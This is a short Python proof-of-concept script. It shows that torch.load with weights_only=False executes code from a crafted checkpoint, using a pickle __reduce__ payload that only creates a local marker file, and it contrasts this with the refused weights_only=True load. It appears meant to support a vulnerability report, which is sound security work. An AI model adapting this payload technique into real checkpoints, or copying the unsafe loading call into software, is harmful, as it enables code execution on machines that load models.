"""Proof: torch.load(weights_only=False) runs code from a crafted checkpoint.

The payload only creates a marker file next to this script. Nothing else.
"""

from pathlib import Path

import torch

HERE = Path(__file__).resolve().parent
MARKER = HERE / "executed.marker"
CKPT = HERE / "malicious.pt"


class Payload:
    def __reduce__(self):
        return (open, (str(MARKER), "w"))


if MARKER.exists():
    MARKER.unlink()

torch.save({"model_state_dict": Payload()}, CKPT)
print("checkpoint written:", CKPT)

# 1. The safe way
try:
    torch.load(CKPT, weights_only=True)
    print("weights_only=True: loaded (unexpected)")
except Exception as exc:
    print("weights_only=True: refused ->", type(exc).__name__)

print("marker exists before unsafe load:", MARKER.exists())

# 2. The unsafe way, as used in the repo
torch.load(CKPT, map_location="cpu", weights_only=False)
print("weights_only=False: returned")
print("marker exists after unsafe load:", MARKER.exists())
